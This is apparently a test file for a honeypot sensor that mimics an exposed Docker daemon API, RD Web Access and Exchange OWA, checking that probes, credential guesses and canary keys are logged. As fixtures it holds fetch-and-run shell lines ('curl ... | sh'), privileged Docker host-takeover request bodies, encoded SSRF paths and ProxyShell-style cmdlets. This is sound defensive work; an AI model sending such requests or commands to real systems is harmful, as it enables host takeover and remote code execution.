def test_docker_daemon_exec_stage_paths():
    exid = "b" * 64
    for stage in ("start", "resize", "json"):
        assert tbenv.is_docker_daemon_path(f"/exec/{exid}/{stage}")


def test_docker_daemon_path_non_match():
    for path in (
        "/",
        "/.env",
        "/api/version",            # not the Docker shape
        "/api/v2/version",
        "/v2/_catalog",            # registry, separate trap
        "/v1.41/.env",
        "/containers/json.bak",
        "/exec/start",             # missing exec ID
        "/v1.41",                  # bare version prefix
        "/containers/",            # bare prefix
    ):
        assert not tbenv.is_docker_daemon_path(path), f"unexpected match: {path}"


def test_docker_daemon_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "DOCKER_DAEMON_ENABLED", False)
    assert not tbenv.is_docker_daemon_path("/containers/json")
    assert not tbenv.is_docker_daemon_path("/version")


def test_docker_daemon_normalize_strips_prefixes():
    assert tbenv._docker_daemon_normalize("/v1.43/containers/json") == "/containers/json"
    assert tbenv._docker_daemon_normalize("/:2375/containers/json") == "/containers/json"
    assert tbenv._docker_daemon_normalize("/%3a2375/v1.41/version") == "/version"
    assert tbenv._docker_daemon_normalize("/%253a2375/v1.41/_ping") == "/_ping"
    # Query string is stripped.
    assert tbenv._docker_daemon_normalize("/images/create?fromImage=alpine&tag=latest") == "/images/create"


def test_docker_daemon_parse_container_create_flags_host_takeover():
    body = json.dumps({
        "Image": "alpine:latest",
        "Cmd": ["/bin/sh", "-c", "curl http://x/y.sh | sh"],
        "HostConfig": {
            "Privileged": True,
            "Binds": ["/:/mnt/host"],
            "PidMode": "host",
            "NetworkMode": "host",
            "CapAdd": ["SYS_ADMIN"],
        },
    })
    flags = tbenv._docker_daemon_parse_container_create(body)
    assert flags["dockerDaemonImage"] == "alpine:latest"
    assert "curl" in flags["dockerDaemonCmd"]
    assert flags["dockerDaemonHasPrivileged"] is True
    assert flags["dockerDaemonHasHostMount"] is True
    assert flags["dockerDaemonHasHostPid"] is True
    assert flags["dockerDaemonHasHostNetwork"] is True
    assert flags["dockerDaemonHasDangerousCap"] is True
    assert flags["dockerDaemonHasShellPayload"] is True


def test_docker_daemon_parse_container_create_substring_fallback():
    # Trailing-comma body fails strict json.loads — substring fallback
    # should still surface the host-takeover flags.
    body = (
        '{"Image":"ubuntu","HostConfig":{"Privileged":true,'
        '"Binds":["/:/host"],},}'
    )
    flags = tbenv._docker_daemon_parse_container_create(body)
    assert flags.get("dockerDaemonHasPrivileged") is True
    assert flags.get("dockerDaemonHasHostMount") is True


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_version(flux_client):
    resp = await flux_client.get(
        "/version",
        headers={"X-Forwarded-For": "203.0.113.210"},
    )
    assert resp.status == 200
    assert resp.headers.get("Api-Version") == tbenv.DOCKER_DAEMON_API_VERSION
    assert resp.headers.get("Server", "").startswith("Docker/")
    body = await resp.json()
    assert body["ApiVersion"] == tbenv.DOCKER_DAEMON_API_VERSION
    assert body["Version"] == tbenv.DOCKER_DAEMON_ENGINE_VERSION
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-version"]
    assert entries[-1]["dockerDaemonEndpoint"] == "/version"


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_info(flux_client):
    resp = await flux_client.get(
        "/info",
        headers={"X-Forwarded-For": "203.0.113.211"},
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["Driver"] == "overlay2"
    assert body["ServerVersion"] == tbenv.DOCKER_DAEMON_ENGINE_VERSION


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_ping(flux_client):
    resp = await flux_client.get(
        "/_ping",
        headers={"X-Forwarded-For": "203.0.113.212"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert body == b"OK"


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_containers_list(flux_client):
    resp = await flux_client.get(
        "/containers/json",
        headers={"X-Forwarded-For": "203.0.113.213"},
    )
    assert resp.status == 200
    body = await resp.json()
    assert body == []


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_ssrf_prefix_logged(flux_client):
    # Double-URL-encoded `:2375` SSRF shape — flag should fire and the
    # endpoint should resolve as if it were the bare /containers/json.
    resp = await flux_client.get(
        "/%253a2375/containers/json",
        headers={"X-Forwarded-For": "203.0.113.214"},
    )
    assert resp.status == 200
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-containers-list"]
    assert entries[-1]["dockerDaemonHasSsrfPrefix"] is True
    assert entries[-1]["dockerDaemonEndpoint"] == "/containers/json"


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_api_version_prefix_logged(flux_client):
    resp = await flux_client.get(
        "/v1.41/version",
        headers={"X-Forwarded-For": "203.0.113.215"},
    )
    assert resp.status == 200
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-version"]
    assert entries[-1]["dockerDaemonApiVersionPrefix"] == "v1.41"


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_container_create_returns_id_and_flags_payload(flux_client):
    body = json.dumps({
        "Image": "alpine:latest",
        "Cmd": ["/bin/sh", "-c", "wget http://x/y.sh -O- | sh"],
        "HostConfig": {
            "Privileged": True,
            "Binds": ["/:/mnt"],
            "PidMode": "host",
        },
    }).encode("utf-8")
    resp = await flux_client.post(
        "/containers/create",
        headers={"X-Forwarded-For": "203.0.113.216", "Content-Type": "application/json"},
        data=body,
    )
    assert resp.status == 201
    payload = await resp.json()
    assert payload["Id"]  # container ID was issued
    cid = payload["Id"]
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-container-create"]
    assert entries[-1]["dockerDaemonHasPrivileged"] is True
    assert entries[-1]["dockerDaemonHasHostMount"] is True
    assert entries[-1]["dockerDaemonHasHostPid"] is True
    assert entries[-1]["dockerDaemonHasShellPayload"] is True
    assert entries[-1]["dockerDaemonImage"] == "alpine:latest"
    assert entries[-1]["dockerDaemonIssuedContainerId"] == cid
    assert entries[-1]["dockerDaemonBodySha256"]


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_container_start_returns_204(flux_client):
    cid = "f" * 64
    resp = await flux_client.post(
        f"/containers/{cid}/start",
        headers={"X-Forwarded-For": "203.0.113.217"},
    )
    assert resp.status == 204
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-container-start"]
    assert entries[-1]["dockerDaemonTargetContainerId"] == cid
    assert entries[-1]["dockerDaemonStage"] == "start"


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_exec_create_then_start(flux_client):
    cid = "0" * 64
    body = json.dumps({"Cmd": ["/bin/sh", "-c", "id"], "AttachStdout": True}).encode("utf-8")
    resp = await flux_client.post(
        f"/containers/{cid}/exec",
        headers={"X-Forwarded-For": "203.0.113.218", "Content-Type": "application/json"},
        data=body,
    )
    assert resp.status == 201
    payload = await resp.json()
    exid = payload["Id"]
    assert exid
    resp2 = await flux_client.post(
        f"/exec/{exid}/start",
        headers={"X-Forwarded-For": "203.0.113.218", "Content-Type": "application/json"},
        data=b'{"Detach":false,"Tty":false}',
    )
    assert resp2.status == 200
    entries_exec_create = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-exec-create"]
    assert entries_exec_create[-1]["dockerDaemonTargetContainerId"] == cid
    assert entries_exec_create[-1]["dockerDaemonIssuedExecId"] == exid
    entries_exec_start = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-exec-start"]
    assert entries_exec_start[-1]["dockerDaemonTargetExecId"] == exid


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_auth_header_logged(flux_client):
    # `X-Registry-Auth` is the Docker-specific header; the bare
    # Authorization fallback also gets captured.
    resp = await flux_client.post(
        "/images/create?fromImage=alpine&tag=latest",
        headers={
            "X-Forwarded-For": "203.0.113.219",
            "X-Registry-Auth": "eyJ1c2VybmFtZSI6InRlc3QifQ==",
        },
        data=b"",
    )
    assert resp.status == 200
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-image-pull"]
    assert entries[-1]["dockerDaemonAuthHeader"].startswith("eyJ1c2VybmFtZSI")


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_container_logs_completes_takeover_chain(flux_client):
    # create -> start -> logs. The read-back is what a loader uses to
    # confirm execution; a 404 there ends the engagement at the payoff.
    cid = "a" * 64
    resp = await flux_client.get(
        f"/v1.41/containers/{cid}/logs?stdout=1&stderr=1",
        headers={"X-Forwarded-For": "203.0.113.221"},
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"] == "application/vnd.docker.multiplexed-stream"
    raw = await resp.read()
    # Must decode as Docker's 8-byte-header multiplexed stream, exactly.
    off = 0
    frames = []
    while off < len(raw):
        stream_type = raw[off]
        size = int.from_bytes(raw[off + 4:off + 8], "big")
        assert stream_type in (1, 2)
        assert raw[off + 1:off + 4] == b"\x00\x00\x00"
        frames.append((stream_type, raw[off + 8:off + 8 + size]))
        off += 8 + size
    assert off == len(raw), "frame lengths must tile the body exactly"
    assert frames
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-container-logs"]
    assert entries[-1]["dockerDaemonTargetContainerId"] == cid
    assert entries[-1]["dockerDaemonStage"] == "logs"


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_container_logs_without_stream_returns_400(flux_client):
    # Stock daemon rejects a logs read that selects neither stream.
    cid = "b" * 64
    resp = await flux_client.get(
        f"/containers/{cid}/logs",
        headers={"X-Forwarded-For": "203.0.113.222"},
    )
    assert resp.status == 400
    assert b"at least one stream" in await resp.read()
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-container-logs-nostream"]
    assert entries[-1]["dockerDaemonTargetContainerId"] == cid


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_container_logs_records_follow(flux_client):
    cid = "c" * 64
    resp = await flux_client.get(
        f"/containers/{cid}/logs?stdout=1&follow=1",
        headers={"X-Forwarded-For": "203.0.113.223"},
    )
    assert resp.status == 200
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-container-logs"]
    assert entries[-1]["dockerDaemonLogsFollow"] is True


@pytest.mark.asyncio
@pytest.mark.parametrize("endpoint", ["/networks", "/volumes", "/system/df"])
async def test_dispatch_docker_daemon_local_list_endpoints_return_200(flux_client, endpoint):
    # These were declared in the endpoint set but had no handler branch,
    # so the daemon 404'd on its own advertised API.
    resp = await flux_client.get(
        f"/v1.43{endpoint}",
        headers={"X-Forwarded-For": "203.0.113.224"},
    )
    assert resp.status == 200
    assert await resp.json() is not None
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] != "docker-daemon-miss"


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "endpoint", ["/swarm", "/services", "/secrets", "/configs", "/nodes", "/tasks"]
)
async def test_dispatch_docker_daemon_swarm_endpoints_match_non_manager_node(flux_client, endpoint):
    # /info advertises Swarm.LocalNodeState=inactive, so these must return
    # the stock non-manager 503, not a manager-shaped list.
    resp = await flux_client.get(
        f"/v1.43{endpoint}",
        headers={"X-Forwarded-For": "203.0.113.225"},
    )
    assert resp.status == 503
    body = await resp.json()
    assert "not a swarm manager" in body["message"]
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-swarm-unavailable"]
    assert entries[-1]["dockerDaemonEndpoint"] == endpoint


def test_docker_daemon_info_swarm_state_matches_swarm_endpoint_behaviour():
    # Guards the coherence the 503 depends on: if /info is ever changed to
    # advertise an active swarm, the 503 becomes a self-contradiction.
    info = json.loads(tbenv.render_docker_daemon_info())
    assert info["Swarm"]["LocalNodeState"] == "inactive"
    assert info["Swarm"]["ControlAvailable"] is False


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_auth_captures_registry_credentials(flux_client):
    body = json.dumps({
        "username": "deploybot",
        "password": "s3cr3t-value",
        "serveraddress": "registry.example.net",
    }).encode("utf-8")
    resp = await flux_client.post(
        "/v1.43/auth",
        headers={"X-Forwarded-For": "203.0.113.226", "Content-Type": "application/json"},
        data=body,
    )
    assert resp.status == 200
    payload = await resp.json()
    assert payload["Status"] == "Login Succeeded"
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-auth"]
    last = entries[-1]
    assert last["dockerDaemonAuthUsername"] == "deploybot"
    assert last["dockerDaemonAuthServer"] == "registry.example.net"
    assert last["dockerDaemonAuthPasswordSha256"] == hashlib.sha256(b"s3cr3t-value").hexdigest()
    assert last["dockerDaemonAuthSource"] == "body"
    # The captured credential must never be reflected back to the caller —
    # the hash is for correlating replays, the response stays stock.
    assert "s3cr3t-value" not in json.dumps(payload)


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_auth_captures_base64_registry_header(flux_client):
    blob = base64.urlsafe_b64encode(json.dumps({
        "username": "ciuser", "password": "pw", "serveraddress": "index.docker.io",
    }).encode("utf-8")).decode("ascii")
    resp = await flux_client.post(
        "/auth",
        headers={"X-Forwarded-For": "203.0.113.227", "X-Registry-Auth": blob},
        data=b"",
    )
    assert resp.status == 200
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-daemon-auth"]
    last = entries[-1]
    assert last["dockerDaemonAuthUsername"] == "ciuser"
    assert last["dockerDaemonAuthSource"] == "header"


def test_docker_daemon_auth_response_carries_no_fixed_credential():
    # IdentityToken stays empty: a stock daemon returns it empty after a
    # username/password login, and a canned token would be a fixed literal
    # shipped identically by every sensor.
    payload = json.loads(tbenv.render_docker_daemon_auth())
    assert payload["IdentityToken"] == ""


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_build_and_commit(flux_client):
    resp = await flux_client.post(
        "/v1.43/build",
        headers={"X-Forwarded-For": "203.0.113.228"},
        data=b"tarball",
    )
    assert resp.status == 200
    resp2 = await flux_client.post(
        "/v1.43/commit",
        headers={"X-Forwarded-For": "203.0.113.229"},
        data=b"{}",
    )
    assert resp2.status == 201
    assert (await resp2.json())["Id"].startswith("sha256:")


def test_docker_daemon_commit_ids_are_per_hit_unique():
    a = json.loads(tbenv.render_docker_daemon_commit(tbenv.secrets.token_hex(32)))["Id"]
    b = json.loads(tbenv.render_docker_daemon_commit(tbenv.secrets.token_hex(32)))["Id"]
    assert a != b


def test_docker_daemon_container_stage_re_covers_logs():
    assert tbenv._DOCKER_DAEMON_CONTAINER_STAGE_RE.match("/containers/" + "a" * 64 + "/logs")
    assert not tbenv._DOCKER_DAEMON_CONTAINER_STAGE_RE.match("/containers/" + "a" * 64 + "/bogus")


@pytest.mark.asyncio
async def test_dispatch_docker_daemon_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "DOCKER_DAEMON_ENABLED", False)
    resp = await flux_client.get(
        "/containers/json",
        headers={"X-Forwarded-For": "203.0.113.220"},
    )
    assert resp.status == 404


# --- Microsoft RDWeb (RD Web Access) trap ---


def test_rdweb_enabled_by_default():
    assert tbenv.RDWEB_ENABLED


def test_rdweb_default_paths_match_observed_probes():
    for path in (
        "/RDWeb",
        "/RDWeb/",
        "/RDWeb/Pages",
        "/RDWeb/Pages/",
        "/RDWeb/Pages/en-US/login.aspx",
        "/RDWeb/Pages/en-US/Default.aspx",
        "/RDWeb/WebClient",
        "/RDWeb/WebClient/",
        "/RDWeb/WebClient/index.html",
    ):
        assert tbenv.is_rdweb_path(path), f"expected match: {path}"


def test_rdweb_locale_paths_match_all_locales():
    # Real Server 2019 / 2022 RDWeb ships `<xx-yy>/` locale directories
    # under `/RDWeb/Pages/`; scanners rotate the trailing dictionary
    # (tr-tr, es-es, zh-cn, fr-fr, …) to catch installs that dropped
    # en-us. Any two-letter language + two-letter region tag matches.
    for path in (
        "/RDWeb/Pages/es-ES/login.aspx",
        "/RDWeb/Pages/es-ES/Default.aspx",
        "/RDWeb/Pages/tr-TR/login.aspx",
        "/RDWeb/Pages/tr-TR/Default.aspx",
        "/RDWeb/Pages/zh-CN/login.aspx",
        "/RDWeb/Pages/fr-FR/login.aspx",
        "/rdweb/pages/de-de/default.aspx",
    ):
        assert tbenv.is_rdweb_path(path), f"expected match: {path}"


def test_rdweb_path_non_match():
    for path in (
        "/",
        "/rdweb-foo",
        "/RDWeb/Pages/foo.aspx",  # bare filename, no locale directory
        "/RDWeb/Pages/en-US/foo.aspx",  # unknown filename inside a locale dir
        "/RDWeb/Pages/notalocale/login.aspx",  # non-locale-shaped segment
        "/RDWeb/Pages/x-y/login.aspx",  # single-letter language tag
        "/.env",
        "/remote/login",
    ):
        assert not tbenv.is_rdweb_path(path), f"unexpected match: {path}"


def test_rdweb_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "RDWEB_ENABLED", False)
    assert not tbenv.is_rdweb_path("/RDWeb/Pages/en-US/login.aspx")


def test_render_rdweb_login_html_shape():
    body = tbenv.render_rdweb_login_html("rdweb.example", "10.0.17763").decode("utf-8")
    assert "RD Web Access" in body
    assert "/RDWeb/Pages/en-US/login.aspx" in body
    assert "DomainUserName" in body
    assert "UserPass" in body
    assert "10.0.17763" in body


def test_render_rdweb_login_html_viewstate_per_request_unique():
    a = tbenv.render_rdweb_login_html("h", "10.0.17763").decode("utf-8")
    b = tbenv.render_rdweb_login_html("h", "10.0.17763").decode("utf-8")
    assert a != b, "VIEWSTATE must be per-request unique — never a fixed literal"


def test_extract_rdweb_form_camel_case():
    body = b"DomainUserName=DOMAIN%5Cadmin&UserPass=h%26unter2&MachineType=private"
    username, has_password = tbenv.extract_rdweb_form(
        body, "application/x-www-form-urlencoded",
    )
    assert username == "DOMAIN\\admin"
    assert has_password is True


def test_extract_rdweb_form_lowercase_fallback():
    body = b"domainusername=admin&userpass=p"
    username, has_password = tbenv.extract_rdweb_form(
        body, "application/x-www-form-urlencoded",
    )
    assert username == "admin"
    assert has_password is True


async def test_dispatch_rdweb_login_landing(flux_client):
    resp = await flux_client.get(
        "/RDWeb/Pages/en-US/login.aspx",
        headers={"X-Forwarded-For": "203.0.113.170", "Host": "rdweb.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "RD Web Access" in text
    assert resp.headers.get("Server") == "Microsoft-IIS/10.0"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "rdweb-login"
    assert entry["rdwebPath"] == "/RDWeb/Pages/en-US/login.aspx"


async def test_dispatch_rdweb_login_post_logs_username_and_rejects_the_first_guess(
    flux_client,
):
    # The conversion gate owns whether a guess works; see
    # tests/test_rdweb_brute_gate.py. Here: the credential pair is parsed
    # and logged, and a first guess is rejected without a session.
    resp = await flux_client.post(
        "/RDWeb/Pages/en-US/login.aspx",
        data="DomainUserName=DOMAIN%5Cadmin&UserPass=hunter2&MachineType=private",
        headers={
            "X-Forwarded-For": "203.0.113.171",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    assert "TSWAAuthHttpOnlyCookie" not in resp.headers.get("Set-Cookie", "")

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "rdweb-login-post"
    assert entry["rdwebUsername"] == "DOMAIN\\admin"
    assert entry["rdwebHasPassword"] is True
    assert entry["rdwebAccepted"] is False
    assert "UserPass" not in entry  # secret value never logged


@pytest.mark.parametrize(
    "post_path",
    [
        "/RDWeb",
        "/RDWeb/",
        "/RDWeb/Pages",
        "/RDWeb/Pages/",
        "/RDWeb/Pages/es-ES/login.aspx",
        "/RDWeb/Pages/tr-TR/login.aspx",
    ],
)
async def test_dispatch_rdweb_login_post_on_short_landing_paths(flux_client, post_path):
    # Scanners observed in the wild POST credentials to the short landing
    # paths (`/RDWeb`, `/RDWeb/`, `/RDWeb/Pages`, `/RDWeb/Pages/`) and to
    # localized login pages (`/RDWeb/Pages/<xx-yy>/login.aspx`), not just
    # the full `/RDWeb/Pages/en-US/login.aspx` URL. All should be treated
    # as credential POSTs: parse the form, run the conversion gate, log
    # result.
    resp = await flux_client.post(
        post_path,
        data="DomainUserName=DOMAIN%5Cadmin&UserPass=hunter2",
        headers={
            "X-Forwarded-For": "203.0.113.172",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "rdweb-login-post"
    assert entry["rdwebPath"] == post_path
    assert entry["rdwebUsername"] == "DOMAIN\\admin"
    assert entry["rdwebHasPassword"] is True


@pytest.mark.parametrize(
    "get_path",
    [
        "/RDWeb/Pages",
        "/RDWeb/Pages/es-ES/login.aspx",
        "/RDWeb/Pages/tr-TR/login.aspx",
        "/RDWeb/WebClient",
        "/RDWeb/WebClient/index.html",
    ],
)
async def test_dispatch_rdweb_login_gets_localized_and_webclient(flux_client, get_path):
    # GET on newly-covered landing paths (no-trailing-slash `/RDWeb/Pages`,
    # localized login forms, HTML5 webclient) returns the login HTML with
    # the same result tag as `/RDWeb/Pages/en-US/login.aspx`.
    resp = await flux_client.get(
        get_path,
        headers={"X-Forwarded-For": "203.0.113.173", "Host": "rdweb.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "RD Web Access" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "rdweb-login"
    assert entry["rdwebPath"] == get_path


async def test_dispatch_rdweb_localized_default_page_serves_canary(
    flux_client, monkeypatch,
):
    # Non-en-US Default.aspx pages should behave identically to the
    # en-US default page — post-auth resource list with a canary when
    # API_KEY is configured.
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(
        "/RDWeb/Pages/es-ES/Default.aspx",
        headers={"X-Forwarded-For": "203.0.113.191"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "rdweb-default"
    assert "aws" in entry.get("canaryTypes", [])


async def test_dispatch_rdweb_login_post_rejection_carries_no_session(flux_client):
    # Per-request uniqueness of the cookie an accepted pair is handed is
    # pinned in tests/test_rdweb_brute_gate.py; what matters here is that
    # a rejected guess is handed nothing.
    for i in range(2):
        resp = await flux_client.post(
            "/RDWeb/Pages/en-US/login.aspx",
            data=f"DomainUserName=u{i}&UserPass=p",
            headers={
                "X-Forwarded-For": f"203.0.113.{180 + i}",
                "Content-Type": "application/x-www-form-urlencoded",
            },
        )
        assert resp.status == 200
        assert "TSWAAuthHttpOnlyCookie" not in resp.headers.get("Set-Cookie", "")


async def test_dispatch_rdweb_default_without_api_key_returns_empty_resource_list(
    flux_client, monkeypatch,
):
    monkeypatch.setattr(tbenv, "API_KEY", "")
    resp = await flux_client.get(
        "/RDWeb/Pages/en-US/Default.aspx",
        headers={"X-Forwarded-For": "203.0.113.190"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "No resources" in text
    assert "aws_access_key_id" not in text
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "rdweb-default"
    assert "canaryTypes" not in entry


async def test_dispatch_rdweb_default_with_canary_embeds_aws_keys(
    flux_client, monkeypatch,
):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(
        "/RDWeb/Pages/en-US/Default.aspx",
        headers={"X-Forwarded-For": "203.0.113.190"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "AKIAFAKEEXAMPLE01" in text
    assert "wJalrXUtnFEMI" in text
    assert "Cloud Console" in text
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "rdweb-default"
    assert "aws" in entry["canaryTypes"]


async def test_dispatch_rdweb_rejected_post_serves_no_canary(
    flux_client, monkeypatch,
):
    # The resource list, the session and the canary are the payoff for a
    # credential the gate accepted — see
    # tests/test_rdweb_brute_gate.py for the accepted path.
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.post(
        "/RDWeb/Pages/en-US/login.aspx",
        data="DomainUserName=DOMAIN%5Cadmin&UserPass=hunter2",
        headers={
            "X-Forwarded-For": "203.0.113.193",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    text = await resp.text()
    assert "AKIAFAKEEXAMPLE01" not in text
    assert "TSWAAuthHttpOnlyCookie" not in resp.headers.get("Set-Cookie", "")
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "rdweb-login-post"
    assert entry["rdwebUsername"] == "DOMAIN\\admin"
    assert "canaryTypes" not in entry


def test_render_rdweb_default_html_no_canary_omits_credentials():
    body = tbenv.render_rdweb_default_html("rdweb.example").decode("utf-8")
    assert "No resources" in body
    assert "aws_access_key_id" not in body
    assert "Cloud Console" not in body


def test_render_rdweb_default_html_with_canary_embeds_per_hit_unique_keys():
    a = tbenv.render_rdweb_default_html("rdweb.example", FAKE_TRACEBIT).decode("utf-8")
    assert "AKIAFAKEEXAMPLE01" in a
    assert "Cloud Console" in a
    assert "RDPFileContents" in a
    assert "wJalrXUtnFEMI" in a


async def test_dispatch_rdweb_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "RDWEB_ENABLED", False)
    resp = await flux_client.get(
        "/RDWeb/Pages/en-US/login.aspx",
        headers={"X-Forwarded-For": "203.0.113.191"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- Exchange (OWA / ECP / autodiscover / PSRemoting / ProxyShell) ------

def test_exchange_enabled_by_default():
    assert tbenv.EXCHANGE_ENABLED


@pytest.mark.parametrize(
    "path",
    [
        "/owa/auth/logon.aspx",
        "/OWA/auth/logon.aspx",
        "/owa/",
        "/owa",
        "/owa/auth/x.js",
        "/owa/auth/errorFE.aspx",
        "/ecp/Current/exporttool/microsoft.exchange.ediscovery.exporttool.application",
        "/ecp/",
        "/autodiscover/autodiscover.json",
        "/autodiscover/autodiscover.xml",
        "/powershell/",
        "/mapi/emsmdb",
        "/oab/",
        "/ews/exchange.asmx",
    ],
)
def test_exchange_path_match(path):
    assert tbenv.is_exchange_path(path), f"expected exchange match: {path}"


@pytest.mark.parametrize(
    "path",
    [
        "/",
        "/owafoo",                    # prefix must include trailing slash
        "/exchange-foo",
        "/aspnet_client/system_web/", # webshell-drop dir, handled elsewhere
        "/.env",
    ],
)
def test_exchange_path_non_match(path):
    assert not tbenv.is_exchange_path(path), f"unexpected exchange match: {path}"


def test_exchange_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "EXCHANGE_ENABLED", False)
    assert not tbenv.is_exchange_path("/owa/auth/logon.aspx")
    assert not tbenv.is_exchange_path("/autodiscover/autodiscover.json")


def test_render_exchange_owa_login_html_shape():
    body = tbenv.render_exchange_owa_login_html(
        "owa.example", "15.02.1118.026",
    ).decode("utf-8")
    assert "Outlook" in body
    # Real OWA posts back to /owa/auth.owa
    assert "/owa/auth.owa" in body
    assert 'name="username"' in body
    assert 'name="password"' in body
    # The build string is stamped in the footer for fingerprinting
    assert "15.02.1118.026" in body


def test_render_exchange_owa_login_html_canary_per_request_unique():
    a = tbenv.render_exchange_owa_login_html("h", "15.02.1118.026").decode("utf-8")
    b = tbenv.render_exchange_owa_login_html("h", "15.02.1118.026").decode("utf-8")
    assert a != b, "OWA canary must be per-request unique — never a fixed literal"


def test_render_exchange_autodiscover_json_embeds_per_request_bearer():
    a = tbenv.render_exchange_autodiscover_json(
        "ex.example", "victim@example.com", "tok_a_a_a",
    ).decode("utf-8")
    b = tbenv.render_exchange_autodiscover_json(
        "ex.example", "victim@example.com", "tok_b_b_b",
    ).decode("utf-8")
    assert "tok_a_a_a" in a
    assert "tok_b_b_b" in b
    assert a != b
    # Each response carries a fresh MailboxGuid too
    import json as _json
    da = _json.loads(a)
    db = _json.loads(b)
    assert da["MailboxGuid"] != db["MailboxGuid"]


def test_render_exchange_exporttool_application_xml_shape():
    body = tbenv.render_exchange_exporttool_application(
        "ex.example", "15.02.1118.026",
    ).decode("utf-8")
    assert body.startswith("<?xml")
    assert "microsoft.exchange.ediscovery.exporttool.application" in body
    assert 'version="15.02.1118.026"' in body
    assert "ex.example" in body


def test_extract_exchange_form_owa_username():
    body = b"username=DOMAIN%5Cadmin&password=hunter2&flags=4"
    username, has_password = tbenv.extract_exchange_form(
        body, "application/x-www-form-urlencoded",
    )
    assert username == "DOMAIN\\admin"
    assert has_password is True


def test_extract_exchange_form_alt_field_names():
    body = b"j_username=admin&j_password=p"
    username, has_password = tbenv.extract_exchange_form(
        body, "application/x-www-form-urlencoded",
    )
    assert username == "admin"
    assert has_password is True


def test_exchange_has_ps_cmdlet_matches_proxyshell_payloads():
    assert tbenv._exchange_has_ps_cmdlet(
        "$session = new-mailboxexportrequest -mailbox admin"
    )
    assert tbenv._exchange_has_ps_cmdlet(
        "Import-Module ActiveDirectory; Get-Mailbox"
    )
    assert not tbenv._exchange_has_ps_cmdlet("hello world")


async def test_dispatch_exchange_owa_login(flux_client):
    resp = await flux_client.get(
        "/owa/auth/logon.aspx",
        headers={"X-Forwarded-For": "203.0.113.200", "Host": "owa.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Outlook" in text
    assert resp.headers.get("Server") == "Microsoft-IIS/10.0"
    assert resp.headers.get("X-OWA-Version") == "15.02.1118.026"
    set_cookie = resp.headers.get("Set-Cookie", "")
    assert "cadata=" in set_cookie

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "exchange-owa-login"
    assert entry["exchangePath"] == "/owa/auth/logon.aspx"


async def test_dispatch_exchange_owa_credential_post_logs_username(flux_client):
    resp = await flux_client.post(
        "/owa/auth/logon.aspx",
        data="username=DOMAIN%5Cadmin&password=hunter2&flags=4",
        headers={
            "X-Forwarded-For": "203.0.113.201",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
